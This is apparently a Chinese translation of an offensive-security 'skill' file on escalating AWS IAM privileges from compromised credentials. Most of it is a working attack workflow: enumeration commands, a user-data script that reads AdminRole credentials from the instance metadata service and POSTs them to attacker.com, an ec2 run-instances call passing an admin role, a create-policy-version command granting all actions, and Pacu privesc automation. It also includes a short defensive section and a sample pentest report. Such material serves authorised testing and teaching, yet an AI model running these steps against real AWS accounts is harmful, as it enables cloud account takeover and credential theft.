---
name: aws-iam-privilege-escalation
title: AWS IAM 权限提升
description: 识别并利用 Amazon Web Services（AWS）中配置错误的身份与访问管理（IAM）权限来提升权限。使用本技能从低权限的已失陷 IAM 用户/角色（例如通过 SSRF）出发，通过滥用 AssumeRole、PassRole、内联策略或资源附加，达到完整的 AdministratorAccess。
platforms: [all]
severity_hint: 按实际影响评估（原难度：expert）
tags: [aws, iam, privilege-escalation, pacu, cloud-security, misconfiguration, pentesting]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/penetration-testing/cloud-security/aws-iam-privilege-escalation/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# AWS IAM 权限提升

## 使用场景
- 当你已获得有效的 AWS 凭据（Access Key ID 与 Secret Access Key）、STS 临时令牌，或攻陷了 EC2 实例元数据服务（IMDS）时。
- 用于评估已失陷云身份的影响范围（blast radius）。
- 当执行白盒云架构审查，或在 AWS 环境中执行红队行动时。


## 前置条件
- 目标环境的授权范围与交战规则
- 攻击/分析平台上已安装适当的工具
- 理解目标技术栈与架构
- 准备好用于记录发现与证据的文档模板

## 工作流程

### 阶段 1：认证与枚举

```bash
# 概念：在提升权限之前，你必须准确了解自己是谁以及拥有哪些权限。

# 1. 配置已失陷的凭据
export AWS_ACCESS_KEY_ID="AKIA..."
export AWS_SECRET_ACCESS_KEY="..."
export AWS_SESSION_TOKEN="..." # 如果使用 STS/IMDS

# 2. 识别当前身份
aws sts get-caller-identity
# 输出：
# {
#     "UserId": "AIDAXXXXXXXXXXXXXXX",
#     "Account": "123456789012",
#     "Arn": "arn:aws:iam::123456789012:user/dev-bob"
# }

# 3. 枚举附加的策略（如果被允许）
aws iam list-attached-user-policies --user-name dev-bob
aws iam list-user-policies --user-name dev-bob

# 注意：如果 `iam:List*` 被拒绝，你必须使用暴力枚举（例如 Pacu 或 Enumerate-IAM）来猜测自己能做什么。
```

### 阶段 2：利用 `iam:PassRole` 与 `ec2:RunInstances`

```bash
# 概念：如果用户可以将角色传递给 EC2 实例，并且能启动该实例，
# 他们就可以为一台新机器分配 Administrator 角色并登录它。

# 前置条件：你已发现存在 `arn:aws:iam::123456789012:role/AdminRole`。

# 1. 创建启动脚本（User Data），将 Admin 凭据发送到你的监听器
cat <<EOF > script.sh
#!/bin/bash
curl http://attacker.com/log -X POST -d "\$(curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/AdminRole)"
EOF

# 2. 启动 EC2 实例，并传递 Admin 角色
aws ec2 run-instances \
    --image-id ami-0abcdef1234567890 \
    --instance-type t2.micro \
    --iam-instance-profile Name="AdminRole" \
    --user-data file://script.sh

# 3. 执行：
# 实例启动，通过 IMDS 承担 AdminRole，并将临时的、拥有完整权限的
# Admin STS 令牌直接 POST 到你的攻击者服务器。
```

### 阶段 3：利用 `iam:CreatePolicyVersion`

```bash
# 概念：AWS 允许一个托管策略拥有 5 个版本。如果你有权限更新自己的策略，
# 就可以授予自己 AdministratorAccess。

# 1. 发现你附加了一个名为 `DevAccessPolicy` 的策略。
aws iam get-policy-version --policy-arn arn:aws:iam::123456789012:policy/DevAccessPolicy --version-id v1

# 2. 在本地创建恶意策略文档
cat <<EOF > admin.json
{
    "Version": "2012-10-17",
    "Statement": [{ "Effect": "Allow", "Action": "*", "Resource": "*" }]
}
EOF

# 3. 推送策略的新版本，并将其设为活动的默认版本
aws iam create-policy-version \
    --policy-arn arn:aws:iam::123456789012:policy/DevAccessPolicy \
    --policy-document file://admin.json \
    --set-as-default

# 你现在是完整的 AWS 管理员。
```

### 阶段 4：使用 Pacu 自动化

```bash
# 概念：手动进行 AWS 利用很繁琐。使用 Rhino Security Labs 的 Pacu 利用框架。

# 1. 启动 Pacu 并配置会话
pacu
Pacu > set_keys

# 2. 自动枚举权限
Pacu > run iam__enum_permissions

# 3. 自动扫描并执行权限提升向量
Pacu > run iam__privesc_scan

# Pacu 将测试 21 条已知的 AWS IAM 提权路径（例如 `UpdateAssumeRolePolicy`、
# `AttachUserPolicy`、`CreateAccessKey`、向 Lambda 的 `PassRole` 等），并尝试自动获得 Admin。
```

#### 决策点 🔀
```mermaid
flowchart TD
    A[Compromise AWS Keys] --> B[Get Caller Identity & Enumerate IAM Policies]
    B --> C{Permissions visible?}
    C -->|Yes| D[Analyze policies for wildcards `*` or dangerous actions]
    C -->|No| E[Use Pacu brute-force enumeration modules]
    D --> F{Can user Launch EC2 or modify Lambda?}
    D --> G{Can user Modify IAM policies or Users?}
    F -->|Yes| H[Pass Admin Role & Extract Keys via IMDS/Reverse Shell]
    G -->|Yes| I[Create Admin Policy Version or Attach Admin Policy to Self]
```

## 🔵 蓝队检测与防御
- **最小权限原则**：除非绝对必要，否则绝不要附加 `AdministratorAccess` 托管策略或使用 `Action: "*"`。应细粒度地定义用户或角色确切需要哪些 API 操作。
- **权限边界**：利用 AWS IAM 权限边界（Permissions Boundaries）设置身份可拥有的最大允许权限。即使攻击者发现了 `iam:CreatePolicyVersion` 缺陷，边界也会阻止其提升到定义沙箱之外的权限。
- **CloudTrail 监控**：主动监控 AWS CloudTrail 日志，查找来自异常 IP 或持续失败（表明 PACU 正在测绘）的高敏感 API 调用。对 `iam:PassRole`、`iam:CreateUser`、`iam:UpdateAssumeRolePolicy` 与 `sts:AssumeRole` 的链式调用立即告警。
- **强制 IMDSv2**：强制所有 EC2 实例使用实例元数据服务版本 2（IMDSv2）。它需要通过 HTTP PUT 请求获取会话令牌，从而有效缓解大多数简单 SSRF 漏洞访问所附加 IAM 角色凭据的问题。

## 关键概念
| 概念 | 描述 |
|---------|-------------|
| IAM 角色 | 一种带有权限策略的 AWS 身份，这些策略决定该身份在 AWS 中能做什么、不能做什么。与用户不同，角色没有长期凭据，且设计为可被承担 |
| `iam:PassRole` | 一种权限，允许用户或服务将 IAM 角色关联到计算资源（如 EC2 实例或 Lambda 函数） |
| IMDS | 实例元数据服务（Instance Metadata Service）；EC2 实例内部位于 `169.254.169.254` 的 API，提供实例相关数据，若附加了角色还包括临时 STS 凭据 |
| STS | 安全令牌服务（Security Token Service）；AWS 服务，使你能够请求临时的、受限权限的凭据 |

## 输出格式
```
渗透测试报告：通过 EC2 PassRole 的 AWS 权限提升
==================================================================
漏洞：IAM 权限提升（T1078.004）
严重程度：严重（CVSS 9.8）
目标：AWS 账户 `123456789012:user/developer-tier-1`

描述：
在评估过程中，利用公共 Web 应用中的 SSRF 漏洞，从 EC2 实例元数据服务（IMDS）提取了属于 `developer-tier-1` IAM 角色的临时 STS 凭据。

对该角色权限的分析揭示了一种不安全的配置，同时允许针对通配符资源（`*`）的 `iam:PassRole` 操作与 `ec2:RunInstances` 操作。这种组合构成了一条严重的权限提升路径。

复现步骤：
1. 使用针对 `http://169.254.169.254/latest/meta-data/iam/security-credentials/developer-tier-1` 的 SSRF Payload 提取凭据。
2. 使用获取到的 Access Key、Secret Key 与 Session Token 在本地配置 AWS CLI。
3. 构造一个恶意编码的 `user-data` bash 脚本，用于检索元数据并通过 `curl` 以 POST 请求外泄。
4. 执行以下 CLI 命令启动一个充当 `ProductionRDSAdmin` 角色的新实例：
   `aws ec2 run-instances --image-id ami-0abc... --instance-type t2.micro --iam-instance-profile Name="ProductionRDSAdmin" --user-data file://payload.sh`
5. 实例启动，并成功将高权限的 `ProductionRDSAdmin` STS 凭据投递到攻击者控制的服务器。

影响：
云隔离的严重失效。低权限的 Web 应用身份完全绕过了限制，提升为能够清除或提取整个生产数据库的 RDS 数据库管理员。
```


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- Rhino Security Labs：[AWS IAM 权限提升路径](https://rhinosecuritylabs.com/aws/aws-privilege-escalation-methods-mitigation/)
- AWS 文档：[授予用户将角色传递给 AWS 服务的权限](https://docs.aws.amazon.com/IAM/latest/UserGuide/id_roles_use_passrole.html)
- GitHub (Pacu)：[AWS 利用框架](https://github.com/RhinoSecurityLabs/pacu)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/penetration-testing/cloud-security/aws-iam-privilege-escalation/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
